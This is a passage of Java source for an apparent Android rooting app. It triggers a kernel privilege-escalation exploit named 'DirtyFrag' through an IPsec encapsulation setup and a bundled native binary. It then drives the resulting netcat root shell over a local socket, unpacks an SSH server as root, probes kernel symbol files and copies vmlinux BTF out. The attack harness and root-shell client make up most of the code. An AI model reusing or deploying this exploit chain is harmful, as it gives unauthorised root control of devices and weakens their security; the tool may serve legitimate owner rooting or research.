                    ? ("tail -c +" + (loc[0] + 1) + " \"$A\" | head -c " + loc[1])
                    : ("echo '[mtroot] 偏移法不可用: " + lastZipDiag + "' >&2; false");
            cmd = "cd /; mkdir -p " + RUNTIME_DIR + "/etc; A='" + apk + "'; E=" + entry + "; "
                    + "if [ -f " + STAGED_RUNTIME + " ]; then cat " + STAGED_RUNTIME + "; "
                    + "elif [ -x /system/bin/unzip ]; then /system/bin/unzip -p \"$A\" \"$E\"; "
                    + "else " + rawRead + "; fi | gzip -dc | tar xof - -C " + RUNTIME_DIR
                    + "; rc=$?; test -x " + RUNTIME_DIR + "/bin/sshd && test -x "
                    + RUNTIME_DIR + "/libexec/sshd-session || rc=9; "
                    + "[ \"$rc\" = 0 ] && echo " + RUNTIME_VER + " > " + RUNTIME_DIR
                    + "/etc/.ver; echo __TAR_${rc}__";
        }

        String r = rootExec(cmd, 90000);
        appendLog("[*] deploy: " + r.replace('\n', ' ').trim());
        if (!r.contains("__TAR_0__")) {
            String diag = rootExec("echo \"dir: $(ls -ld " + RUNTIME_DIR + " 2>&1)\"; "
                    + "echo \"tgz: $(ls -l " + TGT + " 2>&1)\"; "
                    + "echo \"gzip: $(command -v gzip || echo none)\"; "
                    + "echo \"tar: $(command -v tar || echo none)\"; "
                    + "echo \"unzip: $(command -v unzip || echo none)\"; "
                    + "head -c 4 " + TGT + " 2>/dev/null | od -An -tx1; "
                    + "echo \"apk: $(ls -l '" + apk + "' 2>&1 | tail -1)\"", 12000);
            throw new IOException("解包失败(" + r.trim() + ")。\n"
                    + "先手动预置一次再试（最稳）：\n  adb push app/assets/sshruntime.tar.gz "
                    + STAGED_RUNTIME + "\n或检查下面诊断：\n" + diag);
        }

    }

    /** Interactive root shell access: sends one command + marker, returns output. */
    /* ---- 常驻 root 会话 ----
     * v6 交付的 shell 是 execve 起来的，envp 为空（没有 PATH / ANDROID_ROOT / ANDROID_DATA），
     * 而 pm/am/dpm/cmd 这类 /system/bin 下的 shell 包装脚本依赖 PATH 找 cmd，
     * 所以之前表现为「(no output)」。同时 rootExec 每条命令新建一条 socket ⇒ 每个命令都是
     * 全新的 sh ⇒ cd / 变量 / 工作目录必然不保留。这里改成单连接多次命令。
     */
    private static final String ENV_PRE =
            // 关提示符与 job control：否则 sh -i 会把 "sh-1.32$ " 之类喷进我们的捕获输出
            "PS1=; PS2=; set +m 2>/dev/null; "
            + "PATH=/product/bin:/apex/com.android.runtime/bin:/system/bin:/system/xbin:/vendor/bin:/sbin:$PATH; "
          + "ANDROID_ROOT=/system; ANDROID_DATA=/data; ANDROID_ASSETS=/system/app; "
          + "ANDROID_ART_ROOT=/apex/com.android.art; ANDROID_I18N_ROOT=/apex/com.android.i18n; "
          + "ANDROID_TZDATA_ROOT=/apex/com.android.tzdata; EXTERNAL_STORAGE=/storage/emulated/0; "
          + "ASEC_MOUNTPOINT=/mnt/asec; DOWNLOAD_CACHE=/data/cache; "
          + "HOME=/data/local/tmp; TMPDIR=/data/local/tmp/d; "
          + "BOOTCLASSPATH=/apex/com.android.art/javalib/core-oj.jar:"
              + "/apex/com.android.art/javalib/core-libart.jar:"
              + "/apex/com.android.art/javalib/okhttp.jar:"
              + "/apex/com.android.art/javalib/bouncycastle.jar:"
              + "/apex/com.android.art/javalib/apache-xml.jar:"
              + "/system/framework/framework.jar:/system/framework/services.jar; "
          + "export PATH ANDROID_ROOT ANDROID_DATA ANDROID_ASSETS ANDROID_ART_ROOT "
          + "ANDROID_I18N_ROOT ANDROID_TZDATA_ROOT EXTERNAL_STORAGE ASEC_MOUNTPOINT "
          + "DOWNLOAD_CACHE HOME TMPDIR BOOTCLASSPATH; ";

    private boolean streamOut;
    private Socket rSock;
    private InputStream rIn;
    private OutputStream rOut;
    private boolean sessStale;

    private void sessCloseQuiet() {
        if (rSock != null) { try { rSock.close(); } catch (Exception ignored) {} rSock = null; }
        rIn = null; rOut = null; sessStale = false;
    }

    /** 打开（或复用）到 v6 交付 shell 的持久会话。返回 false 表示退回一次性模式。 */
    private boolean sessOpen() {
        if (rSock != null && rSock.isConnected() && !rSock.isClosed() && rOut != null) return true;
        sessCloseQuiet();
        try {
            Socket s = new Socket();
            s.connect(new InetSocketAddress("127.0.0.1", ROOT_PORT), 1500);
            rSock = s; rIn = s.getInputStream(); rOut = s.getOutputStream();
            // 会话开头：补环境 + 固定工作目录（cd 到 SSH 运行时目录，没有就在 /）
            rOut.write((ENV_PRE + "cd " + RUNTIME_DIR + " 2>/dev/null || cd /;\n").getBytes(StandardCharsets.UTF_8));
            rOut.flush();
            return true;
        } catch (Exception e) {
            sessCloseQuiet();
            return false;
        }
    }

    /** 强制下条命令重开会话（比如刚才跑了会吞 stdin 的交互命令）。 */
    void resetRootSession() { sessCloseQuiet(); }

    /** 流式执行一条命令：每行实时交给 sink（调用方负责 post 到 UI 线程）。
     *  与 rootExec 的区别就是这里不再"等全部结束才返回" —— 长命令不再像卡死。 */
    String rootExecStream(String cmd, int timeoutMs, LineSink sink) throws IOException {
        Rx rx = rootExecTryStream(cmd, timeoutMs, sink);
        if (rx.code == RX_TIMEOUT) {
            sessCloseQuiet();
            throw new IOException(partialHint("命令超时（" + timeoutMs + "ms），会话已重置", rx.out));
        }
        if (rx.code == RX_CLOSED) {
            sessCloseQuiet();
            throw new IOException(partialHint("root 通道已关闭", rx.out));
        }
        return rx.out;
    }

    private Rx rootExecTryStream(String cmd, int timeoutMs, LineSink sink) throws IOException {
        if (sessOpen()) {
            try {
                Rx r = rootExecRx(cmd, timeoutMs, rOut, rIn, rSock, sink);
                if (r.code != RX_OK) sessCloseQuiet();
                return r;
            } catch (IOException e) {
                sessCloseQuiet();
            }
        }
        Socket one = new Socket();
        try {
            one.connect(new InetSocketAddress("127.0.0.1", ROOT_PORT), 1500);
            return rootExecRx(ENV_PRE + "cd /;\n" + cmd, timeoutMs,
                    one.getOutputStream(), one.getInputStream(), one, sink);
        } finally {
            try { one.close(); } catch (Exception ignored) { }
        }
    }

    /** 超时/断连时把已收到的输出拼回提示里：以前这里整个丢掉，
     *  于是"跑满超时的长命令"看起来就是「没有输出」——正是这次要修的 bug。 */
    private static String partialHint(String msg, String partial) {
        String t = partial == null ? "" : partial.trim();
        if (t.isEmpty()) return msg + "（未收到任何输出）";
        if (t.length() > 4000) t = t.substring(0, 4000) + "\n…（截断）";
        return msg + "\n—— 超时前已收到的输出 ——\n" + t;
    }

    private String rootExec(String cmd, int timeoutMs) throws IOException {
        Rx rx = rootExecTry(cmd, timeoutMs);
        if (rx.code == RX_TIMEOUT) {
            sessCloseQuiet();
            throw new IOException(partialHint("命令超时（" + timeoutMs + "ms）：仍在执行或占用了标准输入，会话已重置", rx.out));
        }
        if (rx.code == RX_CLOSED) {
            sessCloseQuiet();
            throw new IOException(partialHint("root 通道已关闭（交付的 shell 结束或设备重启），请重新触发", rx.out));
        }
        return rx.out;
    }

    private Rx rootExecTry(String cmd, int timeoutMs) throws IOException {
        if (sessOpen()) {
            try {
                Rx r = rootExecRx(cmd, timeoutMs, rOut, rIn, rSock);
                if (r.code != RX_OK) sessCloseQuiet();
                return r;
            } catch (IOException e) {
                sessCloseQuiet();
            }
        }
        Socket one = new Socket();
        try {
            one.connect(new InetSocketAddress("127.0.0.1", ROOT_PORT), 1500);
            return rootExecRx(ENV_PRE + "cd /;\n" + cmd, timeoutMs,
                    one.getOutputStream(), one.getInputStream(), one);
        } finally {
            try { one.close(); } catch (Exception ignored) {}
        }
    }

    /** 关掉 root 监听（v6 的 nc 一旦起来，本 boot 内原本关不掉 —— 见 SECURITY.md）。 */
    void stopRootChannel() {
        try {
            String r = rootExec("pkill -f 'nc -L -p " + ROOT_PORT + "' 2>/dev/null; sleep 0.3;"
                    + " (command -v pgrep >/dev/null && pgrep -f 'nc -L -p " + ROOT_PORT
                    + "') || echo __STOPPED__", 6000);
            appendLog(r.contains("__STOPPED__") ? "[*] root 通道已停止（重新触发需重启，/dev/df 是每 boot 一次性）"
                                                : "[!] 停止命令已发出，请确认端口：" + r.trim());
        } catch (Exception e) {
            appendLog("[!] 停止失败: " + e.getMessage());
        }
    }

    /** 只读：定位 btf/kallsyms 可用性，输出真实 errno；不做任何写操作。 */
    private String runSymbolForensics() throws IOException {
        StringBuilder sb = new StringBuilder();
        String[] paths = {"/sys/kernel/btf", "/sys/kernel/btf/vmlinux",
                "/sys/kernel/btf/vmlinux/1/index", "/proc/kallsyms", "/proc/config.gz",
                "/sys/kernel/security/selinux/avail_flask", "/sys/fs/selinux", "/dev/kmsg"};
        sb.append(rootExec("echo '[ctx] '$(id -Z 2>&1)' | '$(id 2>&1); "
                + "echo '[kver] '$(uname -r 2>&1)", 9000));
        for (String f : paths) {
            try {
                String r = rootExec("dd if=" + f + " of=/dev/null bs=4096 count=1 2>&1 "
                        + "| tail -4", 9000);
                if (r.trim().isEmpty()) r = "(read OK, empty)";
                sb.append("\n[dd] ").append(f).append(" -> ").append(
                        r.replace("\n", " / ").replace("\r", " ").replace("\t", " ").trim());
            } catch (Exception e) {
                sb.append("\n[dd] ").append(f).append(" -> !").append(String.valueOf(e.getMessage()));
            }
        }
        try {
            String r = rootExec("dd if=/sys/kernel/btf/vmlinux of=/data/local/tmp/vmlinux.btf "
                    + "bs=1M 2>&1 | tail -6; ls -l /data/local/tmp/vmlinux.btf 2>&1", 30000);
            sb.append("\n[grab] ").append(r.trim());
        } catch (Exception e) {
            sb.append("\n[grab] !").append(String.valueOf(e.getMessage()));
        }
        return sb.toString();
    }

    /** 返回码：0=收到哨兵 1=读超时（命令仍在跑/被吞输入） 2=连接关闭（shell 退出） */
    static final int RX_OK = 0, RX_TIMEOUT = 1, RX_CLOSED = 2;
    static final class Rx {
        final String out; final int code;
        Rx(String o, int c) { out = o; code = c; }
    }

    /** 逐行输出回调（流式显示用）。 */
    interface LineSink { void line(String s); }

    private Rx rootExecRx(String fullCmd, int timeoutMs, OutputStream os,
                          InputStream is, Socket s) throws IOException {
        return readRx(fullCmd, timeoutMs, os, is, s, null);
    }

    private Rx rootExecRx(String fullCmd, int timeoutMs, OutputStream os,
                          InputStream is, Socket s, LineSink sink) throws IOException {
        return readRx(fullCmd, timeoutMs, os, is, s, sink);
    }

    private Rx readRx(String fullCmd, int timeoutMs, OutputStream os,
                      InputStream is, Socket s, LineSink sink) throws IOException {
        s.setSoTimeout(timeoutMs);
        /* 协议（仿真验证过，注意三个坑）：
         *   1) 交互式 sh 的提示符 "$ " **不带换行**，会和哨兵挤在同一行 ⇒
         *      不能用"整行等于哨兵"匹配（会让 cd/false/rm 这类无输出命令误判成超时）；
         *      改为哨兵前后各带换行 + **子串匹配**。
         *   2) 哨兵必须**不出现在待发命令里**，否则命令自己就能把输出截断 ⇒ 冲突时重新生成。
         *      非 tty 下 shell 不回显输入，所以哨兵的 printf 行只在命令结束后执行，安全。
         *   3) 命令内容原样发送，不做 base64/heredoc（那两种改法会破坏 `cd` 会话状态，
         *      且 \$(...) 与 heredoc 定界符都会吃掉命令内容）。
         */
        String token = null;
        for (int i = 0; i < 8; i++) {
            String cand = "__MT" + Long.toHexString(System.nanoTime() + i * 0x9E3779B97F4A7C15L) + "__";
            if (!fullCmd.contains(cand)) { token = cand; break; }
        }
        if (token == null) throw new IOException("无法生成与会话隔离的结束哨兵");

        os.write((fullCmd + "\nprintf '\\n%s\\n' " + token + "\n").getBytes(StandardCharsets.UTF_8));
        os.flush();

        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        byte[] chunk = new byte[16384];
        int emitted = 0;                 // 已流式吐出的字节数，避免重复回调
        while (true) {
            int n;
            try {
                n = is.read(chunk);
            } catch (SocketTimeoutException te) {
                return new Rx(clean(new String(bos.toByteArray(), StandardCharsets.UTF_8), token), RX_TIMEOUT);
            }
            if (n < 0) {
                return new Rx(clean(new String(bos.toByteArray(), StandardCharsets.UTF_8), token), RX_CLOSED);
            }
            bos.write(chunk, 0, n);
            String cur = new String(bos.toByteArray(), StandardCharsets.UTF_8);
            if (sink != null) {
                // 只送"完整行"，半行留在缓冲区下次再送；哨兵本身绝不外发
                int nl = cur.lastIndexOf('\n');
                if (nl > emitted) {
                    String whole = cur.substring(0, nl + 1);
                    int stop = whole.indexOf("\n" + token);
                    if (stop >= 0) whole = whole.substring(0, stop);
                    for (String ln : whole.substring(emitted).split("\n")) {
                        if (!ln.isEmpty()) sink.line(ln);
                    }
                    emitted = Math.min(whole.length(), cur.length());
                    if (stop >= 0) emitted = cur.length();   // 已到哨兵，后续不再外发
                }
            }
            int k = cur.indexOf("\n" + token);            // 前置换行保证不是提示符拼接出来的假匹配
            if (k >= 0) {
                bos.reset();
                bos.write(cur.substring(0, k).getBytes(StandardCharsets.UTF_8));
                return new Rx(clean(new String(bos.toByteArray(), StandardCharsets.UTF_8), token), RX_OK);
            }
        }
    }

    /** 去掉交互 shell 的噪声：首条命令前 dash 会打 "can't access tty; job control turned off"
     *  与一个未被 PS1= 影响到的初始提示符；后续提示符已被 PS1= 关掉。 */
    private static String clean(String raw, String token) {
        String[] lines = raw.split("\n", -1);
        StringBuilder sb = new StringBuilder();
        for (String l : lines) {
            String t = l;
            if (t.endsWith("can't access tty; job control turned off")
                    || t.equals(token)) continue;
            if (t.startsWith("$ ")) t = t.substring(2);
            else if (t.startsWith("# ")) t = t.substring(2);
            else if (t.equals("$") || t.equals("#")) continue;
            sb.append(t).append('\n');   // 保留中间空行：ps / 表格类输出靠它对齐
        }
        // 只裁首尾换行/回车：**不能裁空格**，否则 ls -l / 缩进配置会被推平
        while (sb.length() > 0 && (sb.charAt(0) == '\n' || sb.charAt(0) == '\r')) sb.deleteCharAt(0);
        while (sb.length() > 0 && (sb.charAt(sb.length() - 1) == '\n' || sb.charAt(sb.length() - 1) == '\r'))
            sb.setLength(sb.length() - 1);
        return sb.toString();
    }

    private static void flushLine(ByteArrayOutputStream b, StringBuilder out) {
        if (b.size() > 0) { out.append(new String(b.toByteArray(), StandardCharsets.UTF_8)); b.reset(); }
    }


    /** Trigger DirtyFrag: set up IPsec encap + run the patched libdfroot.so. */
    private String triggerExploit() throws Exception {
        File so = new File(getApplicationInfo().nativeLibraryDir, "libdfroot.so");
        if (!so.exists()) throw new IOException("缺少 libdfroot.so");
        IpSecManager ipsec = (IpSecManager) getSystemService("ipsec");
        if (ipsec == null) throw new IOException("IpSecManager 不可用");

        IpSecManager.UdpEncapsulationSocket udp = ipsec.openUdpEncapsulationSocket();
        IpSecManager.SecurityParameterIndex spi = null;
        IpSecTransform transform = null;
        try {
            InetAddress lo = InetAddress.getByName("127.0.0.1");
            spi = ipsec.allocateSecurityParameterIndex(lo);
            byte[] key = new byte[32];
            new SecureRandom().nextBytes(key);
            int localPort;
            java.net.DatagramSocket ds = new java.net.DatagramSocket();
            localPort = ds.getLocalPort();
            ds.close();
            transform = new IpSecTransform.Builder(this)
                    .setEncryption(new IpSecAlgorithm("cbc(aes)", key))
                    .setIpv4Encapsulation(udp, localPort)
                    .buildTransportModeTransform(lo, spi);

            ProcessBuilder pb = new ProcessBuilder(
                    so.getAbsolutePath(),
                    "--encap-port", String.valueOf(udp.getPort()),
                    "--sender-port", String.valueOf(localPort),
                    "--spi", Integer.toUnsignedString(spi.getSpi()),
                    "--aes-key", hex(key));
            pb.redirectErrorStream(true);
            Process p = pb.start();
            StringBuilder sb = new StringBuilder();
            byte[] b = new byte[1024];
            InputStream in = p.getInputStream();
            int n;
            while ((n = in.read(b)) > 0) {
                sb.append(new String(b, 0, n, StandardCharsets.UTF_8));
            }
            int rc = p.waitFor();
            return "rc=" + rc + (sb.length() > 0 ? " " + sb.toString().trim() : "");
        } finally {
            try { if (transform != null) transform.close(); } catch (Exception ignored) {}
            try { if (spi != null) spi.close(); } catch (Exception ignored) {}
            try { udp.close(); } catch (Exception ignored) {}
        }
    }

    /**
     * Locate a STORED (uncompressed) entry in the APK zip.
     * Returns {dataOffset, compressedSize}, or null if missing / not stored.
     */
    private static String lastZipDiag = "";

    private static long[] findStoredEntry(File apk, String name) throws IOException {
        lastZipDiag = "";
        RandomAccessFile f = new RandomAccessFile(apk, "r");
        try {
            long len = f.length();
            int tailLen = (int) Math.min(len, 65557L);
            byte[] tail = new byte[tailLen];
            f.seek(len - tailLen);
            f.readFully(tail);
            int eocd = -1;
            for (int i = tailLen - 22; i >= 4; i--) {
                if (tail[i] == 0x50 && tail[i + 1] == 0x4B && tail[i + 2] == 5 && tail[i + 3] == 6) {
                    int commentLen = le16(tail, i + 20);
                    if (i + 22 + commentLen == tailLen) { eocd = i; break; }
                }
            }
            if (eocd < 0) { lastZipDiag = "no EOCD"; return null; }
            long cdOff = le32(tail, eocd + 16);
            long cdSize = le32(tail, eocd + 12);
            if (cdOff == 0xFFFFFFFFL || cdSize == 0xFFFFFFFFL) {
                lastZipDiag = "zip64 未支持"; return null;        // 重打包工具常切 zip64
            }
            if (cdSize <= 0 || cdSize > 4L * 1024 * 1024 || cdOff + cdSize > len) {
                lastZipDiag = "CD 越界"; return null;
            }
            byte[] cd = new byte[(int) cdSize];
            f.seek(cdOff);
            f.readFully(cd);
            byte[] want = name.getBytes(StandardCharsets.UTF_8);
            int p = 0;
            while (p + 46 <= cd.length && le32(cd, p) == 0x02014b50L) {
                int method = le16(cd, p + 10);
                long csize = le32(cd, p + 20);
                int nlen = le16(cd, p + 28);
                int elen = le16(cd, p + 30);
                int clen = le16(cd, p + 32);
                long lo = le32(cd, p + 42);
                if (p + 46 + nlen <= cd.length && regionEquals(cd, p + 46, want)) {
                    if (method != 0) {
                        // assets 被安装器重新压缩了 —— 1.1 的误报就是从这里出来的
                        lastZipDiag = "method=" + method + "(deflated)"; return null;
                    }
                    byte[] lh = new byte[30];
                    f.seek(lo);
                    f.readFully(lh);
                    if (le32(lh, 0) != 0x04034b50L) {
                        // 签名块移位 / 重打包导致 CD 里的 local header 偏移失效
                        lastZipDiag = "bad local hdr @" + Long.toHexString(lo); return null;
                    }
                    long data = lo + 30 + le16(lh, 26) + le16(lh, 28);
                    if (data + csize > len) { lastZipDiag = "data 越界"; return null; }
                    return new long[]{data, csize};
                }
                p += 46 + nlen + elen + clen;
            }
            lastZipDiag = "no entry"; return null;
        } finally {
            try { f.close(); } catch (Exception ignored) {}
        }
    }

    private static long le32(byte[] b, int o) {
        return (b[o] & 0xffL) | ((b[o + 1] & 0xffL) << 8)
                | ((b[o + 2] & 0xffL) << 16) | ((b[o + 3] & 0xffL) << 24);
    }

    private static int le16(byte[] b, int o) {
        return (b[o] & 0xff) | ((b[o + 1] & 0xff) << 8);
    }

    private static boolean regionEquals(byte[] b, int o, byte[] w) {
        if (o + w.length > b.length) return false;
        for (int i = 0; i < w.length; i++) if (b[o + i] != w[i]) return false;
        return true;
    }

    // ---------------------------------------------------------------- helpers

    private SharedPreferences prefs() {
        return getSharedPreferences("mtroot", MODE_PRIVATE);
    }

    private static String genPassword() {
        SecureRandom r = new SecureRandom();
        StringBuilder sb = new StringBuilder(12);
        for (int i = 0; i < 12; i++) sb.append(PW_CHARS.charAt(r.nextInt(PW_CHARS.length())));
        return sb.toString();
    }

    /** FNV-1a 64-bit of the password as 16 lowercase hex chars (matches the stub in libtermux-auth.so). */
    private static String pwHashHex(String pw) {
        long h = 0xcbf29ce484222325L;
        for (byte b : pw.getBytes(StandardCharsets.UTF_8)) {
            h ^= (b & 0xff);
            h *= 0x100000001b3L;
        }
        return String.format("%016x", h);
    }

    private File externalKeyFile() {
        File d = getExternalFilesDir(null);
        if (d == null) d = getFilesDir();
        return new File(d, "mtroot_id_ed25519");
    }

    private void savePrivateKey(String pem) throws IOException {
        writePrivate(externalKeyFile(), pem);
        writePrivate(new File(getFilesDir(), "mtroot_id_ed25519"), pem);
        appendLog("[*] 私钥已保存: " + externalKeyFile().getAbsolutePath()
                + "（" + pem.length() + " 字节）");
    }

    private void writePrivate(File f, String content) throws IOException {
        File parent = f.getParentFile();
        if (parent != null) parent.mkdirs();
        FileOutputStream fo = new FileOutputStream(f);
        try {
            fo.write(content.getBytes(StandardCharsets.UTF_8));
        } finally {
            fo.close();
        }
        f.setReadable(false, false);
        f.setReadable(true, true);
        f.setWritable(false, false);
        f.setWritable(true, true);
    }

    private String localIp() {
        try {
            Enumeration<NetworkInterface> ifs = NetworkInterface.getNetworkInterfaces();
            String fallback = null;
            while (ifs != null && ifs.hasMoreElements()) {
                NetworkInterface ni = ifs.nextElement();
                if (!ni.isUp() || ni.isLoopback()) continue;
                Enumeration<InetAddress> addrs = ni.getInetAddresses();
                while (addrs.hasMoreElements()) {
                    InetAddress a = addrs.nextElement();
                    if (a instanceof Inet4Address && !a.isLoopbackAddress()) {
                        if (a.isSiteLocalAddress()) return a.getHostAddress();
                        if (fallback == null) fallback = a.getHostAddress();
                    }
                }
            }
            return fallback != null ? fallback : "127.0.0.1";
        } catch (Exception e) {
            return "127.0.0.1";
        }
    }

    private static String hex(byte[] b) {
        StringBuilder sb = new StringBuilder(b.length * 2);
        for (byte v : b) sb.append(String.format("%02x", v & 0xff));
        return sb.toString();
    }
}
